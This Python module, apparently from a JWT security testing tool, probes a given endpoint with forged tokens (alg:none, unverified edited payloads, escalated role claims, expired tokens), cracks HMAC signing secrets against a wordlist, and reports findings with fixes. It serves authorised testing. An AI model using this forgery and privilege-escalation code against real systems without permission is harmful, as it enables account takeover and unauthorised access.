"""Take a token the login gave you, and see whether the server checks it.

A login that hands back a JWT is not usually beaten at the login. The
password is fine, the form is fine, and the way in is one step later: the
server reads the token on every request afterwards, and the question is
whether it *verifies* it or merely *decodes* it.

That question matters more when the token carries authority. A payload
holding `roleProfile`, `permissions` and `groups` is a set of instructions to
the server about what this person may do -- and if any of it is trusted
without checking the signature, changing one word in the payload is the whole
attack. No password, no login, no brute force.

The five ways that goes wrong, each tried here against an endpoint you name:

  none          `alg` set to "none" and the signature cut off. Some libraries
                still accept it, because the specification allows the value
                and the library obeys the header it was handed.
  unsigned      the payload edited and the original signature left in place.
                Passes anywhere the token is decoded but never verified.
  escalated     the same, but the change is to the authority claims. This is
                the one that turns a normal account into an administrator.
  expired       `exp` moved into the past. A token that outlives its expiry
                is a session that cannot be ended.
  weak secret   HMAC signatures tried against a wordlist. A guessable secret
                means valid tokens can be minted for anyone, and nothing on
                the server can tell the difference.

**This needs a token you were legitimately given, and an endpoint you are
allowed to test.** It forges nothing on its own and discovers nothing: every
target is typed by the caller.
"""

import base64
import binascii
import hashlib
import hmac
import json
import time
import urllib.error
import urllib.parse
import urllib.request

# Secrets that appear in tutorials, default configs and half-finished
# services. Short on purpose -- if the secret is on this list the problem is
# not that the list is short.
COMMON_SECRETS = (
    "secret", "secretkey", "secret_key", "jwt_secret", "jwtsecret",
    "your-256-bit-secret", "your_jwt_secret", "changeme", "password",
    "supersecret", "super_secret", "key", "mykey", "test", "dev",
    "development", "production", "admin", "token", "jwtkey", "私",
    "qwerty", "123456", "1234567890", "abc123", "letmein",
    "s3cr3t", "SecretKey", "JWTSecretKey", "MyVeryStrongSecret",
)

# Claims that decide what someone may do, rather than who they are.
AUTHORITY_CLAIMS = ("role", "roles", "roleprofile", "role_profile",
                    "permissions", "perms", "scope", "scopes", "groups",
                    "authorities", "isadmin", "is_admin", "admin", "tier",
                    "plan", "tenant", "org", "level")

TIMEOUT = 15
PAUSE = 0.15


def _b64(segment):
    padding = "=" * (-len(segment) % 4)
    return base64.urlsafe_b64decode(segment + padding)


def _b64e(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def split(token):
    """token -> (header, payload, signature text, header text, payload text)."""
    token = (token or "").strip()
    if token.lower().startswith("bearer "):
        token = token[7:].strip()
    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError("a JWT has three dot-separated segments; this has %d"
                         % len(parts))
    try:
        header = json.loads(_b64(parts[0]))
        payload = json.loads(_b64(parts[1]))
    except (binascii.Error, ValueError) as exc:
        raise ValueError("could not decode the token: %s" % exc)
    return header, payload, parts[2], parts[0], parts[1]


def rebuild(header, payload, signature=""):
    """Assemble a token from parts, signature left as given."""
    head = _b64e(json.dumps(header, separators=(",", ":")).encode())
    body = _b64e(json.dumps(payload, separators=(",", ":")).encode())
    return head + "." + body + "." + signature


def sign_hs(header, payload, secret, algorithm="HS256"):
    digest = {"HS256": hashlib.sha256, "HS384": hashlib.sha384,
              "HS512": hashlib.sha512}[algorithm]
    head = _b64e(json.dumps(header, separators=(",", ":")).encode())
    body = _b64e(json.dumps(payload, separators=(",", ":")).encode())
    signing = (head + "." + body).encode("ascii")
    key = secret.encode("utf-8") if isinstance(secret, str) else secret
    return head + "." + body + "." + _b64e(hmac.new(key, signing, digest).digest())


def crack(token, words=COMMON_SECRETS):
    """Try a wordlist against an HMAC signature. Returns the secret or None.

    Offline and instant: no request is sent and the server never learns this
    happened. That is exactly why a weak signing secret is worse than a weak
    password -- nothing rate-limits it and nothing logs it.
    """
    header, _payload, signature, head, body = split(token)
    algorithm = str(header.get("alg", "")).upper()
    if algorithm not in ("HS256", "HS384", "HS512"):
        return None
    digest = {"HS256": hashlib.sha256, "HS384": hashlib.sha384,
              "HS512": hashlib.sha512}[algorithm]
    signing = (head + "." + body).encode("ascii")
    try:
        want = _b64(signature)
    except binascii.Error:
        return None
    for word in words:
        got = hmac.new(word.encode("utf-8"), signing, digest).digest()
        if hmac.compare_digest(got, want):
            return word
    return None


def authority_in(payload):
    """Which claims in this token are telling the server what to allow."""
    found = {}
    for key, value in payload.items():
        if key.lower() in AUTHORITY_CLAIMS:
            found[key] = value
    return found


class Probe:
    """One request made with one token."""

    __slots__ = ("label", "url", "token", "status", "length", "text",
                 "error", "elapsed")

    def __init__(self, label, url, token):
        self.label = label
        self.url = url
        self.token = token
        self.status = 0
        self.length = 0
        self.text = ""
        self.error = ""
        self.elapsed = 0.0

    @property
    def accepted(self):
        """Did the server act on this token?

        Measured against the real one rather than guessed: anything in the
        2xx range that is not an auth refusal counts, and 401/403 never do.
        """
        if self.error or self.status == 0:
            return False
        if self.status in (401, 403):
            return False
        return 200 <= self.status < 400

    def as_curl(self):
        return ("curl -i %s -H 'Authorization: Bearer %s'"
                % (_quote(self.url), self.token))


def _quote(text):
    return "'" + str(text).replace("'", "'\\''") + "'"


def probe(url, token, label, header_name="Authorization", scheme="Bearer",
          pause=PAUSE):
    """Send one request carrying one token."""
    from . import netinfo

    result = Probe(label, url, token)
    value = ("%s %s" % (scheme, token)) if scheme else token
    request = urllib.request.Request(
        url, headers={header_name: value, "Accept": "application/json",
                      "User-Agent": "ajna-forge/0.1"})
    started = time.time()
    try:
        with netinfo.opener_for(url).open(request, timeout=TIMEOUT) as response:
            result.status = response.status
            raw = response.read(100000)
    except urllib.error.HTTPError as exc:
        result.status = exc.code
        raw = exc.read(100000) if hasattr(exc, "read") else b""
    except Exception as exc:                                    # noqa: BLE001
        result.error = "%s: %s" % (type(exc).__name__, exc)
        raw = b""
    result.elapsed = time.time() - started
    result.text = raw.decode("utf-8", "replace")
    result.length = len(raw)
    if pause:
        time.sleep(pause)
    return result


class Finding:
    __slots__ = ("kind", "severity", "what", "proof", "probe")

    def __init__(self, kind, severity, what, proof, probe=None):
        self.kind = kind
        self.severity = severity
        self.what = what
        self.proof = proof
        self.probe = probe


# --- the forgeries ----------------------------------------------------------

def run(url, token, on_step=None, header_name="Authorization",
        scheme="Bearer"):
    """Try each forgery against `url`. Returns (findings, the real probe).

    The real token goes first and has to work. Without that there is nothing
    to compare against: a 401 for a forged token proves nothing if the server
    would have answered 401 for the genuine one too.
    """
    findings = []
    try:
        header, payload, signature, _h, _b = split(token)
    except ValueError as exc:
        return [Finding("bad-token", "high", "That is not a JWT.", str(exc))], None

    if on_step:
        on_step("baseline", "checking the real token still works")
    real = probe(url, token, "the real token", header_name, scheme)
    if not real.accepted:
        return [Finding(
            "baseline-failed", "high",
            "The genuine token was not accepted by %s." % url,
            "Answered %d%s. Every result below would be meaningless: a "
            "refusal proves nothing when the real token is refused too. "
            "Check the URL, the header name, or whether the token has "
            "expired." % (real.status, " (%s)" % real.error if real.error else ""),
            real)], real

    # 1. alg:none
    if on_step:
        on_step("none", 'alg set to "none", signature removed')
    stripped = dict(header)
    stripped["alg"] = "none"
    forged = rebuild(stripped, payload, "")
    result = probe(url, forged, 'alg:"none"', header_name, scheme)
    if result.accepted:
        findings.append(Finding(
            "alg-none", "high",
            'A token with alg:"none" and no signature was accepted.',
            "The server obeyed the algorithm named in the header, which the "
            "attacker writes. Anyone can mint a token for anyone. The fix is "
            "to decide the algorithm on the server and reject every other "
            "one, never to read it from the token.", result))

    # 2. payload changed, original signature kept
    if on_step:
        on_step("unsigned", "payload edited, signature left alone")
    tampered = dict(payload)
    marker = "ajna-forge-%d" % int(time.time())
    for claim in ("sub", "username", "user_id", "uid", "name", "email"):
        if claim in tampered:
            tampered[claim] = marker
            break
    else:
        tampered["ajna_probe"] = marker
    forged = rebuild(header, tampered, signature)
    result = probe(url, forged, "edited payload, old signature",
                   header_name, scheme)
    if result.accepted:
        findings.append(Finding(
            "signature-not-verified", "high",
            "A token whose payload was edited, keeping the old signature, "
            "was accepted.",
            "The signature was not checked at all -- the token is being "
            "decoded, not verified. Every claim inside it is now attacker "
            "input, including whatever decides authority.", result))

    # 3. the same, aimed at whatever grants authority
    authority = authority_in(payload)
    if authority:
        if on_step:
            on_step("escalate", "raising %s" % ", ".join(sorted(authority)))
        escalated = dict(payload)
        for key, value in authority.items():
            escalated[key] = _raise(key, value)
        forged = rebuild(header, escalated, signature)
        result = probe(url, forged, "authority claims raised",
                       header_name, scheme)
        if result.accepted:
            findings.append(Finding(
                "privilege-escalation", "high",
                "A token with %s rewritten was accepted."
                % " and ".join(sorted(authority)),
                "These claims are what the server uses to decide what this "
                "account may do, and they came back changed and unchecked. "
                "Authority has to be looked up on the server from the "
                "identity, not read out of a token the caller holds.",
                result))

    # 4. an expired token
    if "exp" in payload:
        if on_step:
            on_step("expired", "exp moved into the past")
        stale = dict(payload)
        stale["exp"] = int(time.time()) - 86400
        forged = rebuild(header, stale, signature)
        result = probe(url, forged, "expired token", header_name, scheme)
        if result.accepted:
            findings.append(Finding(
                "expiry-ignored", "medium",
                "A token whose exp is a day in the past was accepted.",
                "Nothing checks the expiry, so no session can ever be ended. "
                "A token that leaks once -- a screenshot, a log line, a "
                "support ticket -- is valid for ever.", result))

    # 5. the signing secret itself
    if on_step:
        on_step("secret", "%d common secrets, offline" % len(COMMON_SECRETS))
    secret = crack(token)
    if secret:
        proper = sign_hs(header, dict(payload), secret,
                         str(header.get("alg", "HS256")).upper())
        result = probe(url, proper, "token signed with the cracked secret",
                       header_name, scheme)
        findings.append(Finding(
            "weak-secret", "high",
            "The signing secret is %r." % secret,
            "Found offline against a %d-word list, so nothing on the server "
            "saw it happen and nothing rate-limited it. With this, valid "
            "tokens can be minted for any user with any authority, and no "
            "check anywhere can tell them from real ones.%s"
            % (len(COMMON_SECRETS),
               " A token signed with it was accepted." if result.accepted
               else ""),
            result if result.accepted else None))

    order = {"high": 0, "medium": 1, "low": 2}
    findings.sort(key=lambda f: order.get(f.severity, 3))
    return findings, real


def _raise(key, value):
    """What "more authority" looks like for this claim's shape."""
    lowered = key.lower()
    if isinstance(value, bool):
        return True
    if isinstance(value, list):
        return list(value) + ["admin", "superadmin", "*"]
    if isinstance(value, (int, float)):
        return 9999
    if isinstance(value, str):
        if lowered in ("permissions", "perms", "scope", "scopes"):
            # A list flattened into a string keeps its separator.
            separator = "," if "," in value else " "
            return value + separator + "*"
        return "Super Admin"
    return value


def inspect(token):
    """What this token says, before anything is sent.

    Reading it is free and it is the part people skip. A token that carries
    its own authority is a different risk from one that carries only an id,
    and you can tell which you have without touching the server.
    """
    header, payload, signature, _h, _b = split(token)
    notes = []

    algorithm = str(header.get("alg", "")).upper()
    if algorithm in ("NONE", ""):
        notes.append(("high", "alg is %r -- this token is unsigned." % algorithm))
    elif algorithm.startswith("HS"):
        notes.append(("info", "%s: one shared secret signs and verifies. "
                              "Whoever can verify can also forge." % algorithm))
    elif algorithm.startswith(("RS", "ES", "PS")):
        notes.append(("info", "%s: signed with a private key, verified with a "
                              "public one. Forging needs the private key."
                      % algorithm))

    authority = authority_in(payload)
    if authority:
        notes.append(("high" if len(authority) > 1 else "medium",
                      "The token carries authority, not just identity: %s. "
                      "If any of it is trusted without verifying the "
                      "signature, editing it is the whole attack."
                      % ", ".join(sorted(authority))))

    expiry = payload.get("exp")
    if expiry is None:
        notes.append(("medium", "No exp claim -- this token never expires on "
                                "its own."))
    else:
        try:
            hours = (float(expiry) - time.time()) / 3600
            if hours > 24:
                notes.append(("medium", "Valid for another %.0f hours. A long "
                                        "life is a long window for a leak."
                              % hours))
            elif hours < 0:
                notes.append(("info", "Expired %.0f hours ago." % -hours))
        except (TypeError, ValueError):
            notes.append(("medium", "exp is %r, which is not a timestamp."
                          % expiry))

    for claim in ("password", "pwd", "secret", "api_key", "token", "ssn",
                  "card"):
        if claim in {k.lower() for k in payload}:
            notes.append(("high", "The payload contains a %r claim. A JWT is "
                                  "signed, not encrypted -- anyone holding it "
                                  "can read that." % claim))

    return header, payload, len(signature), notes
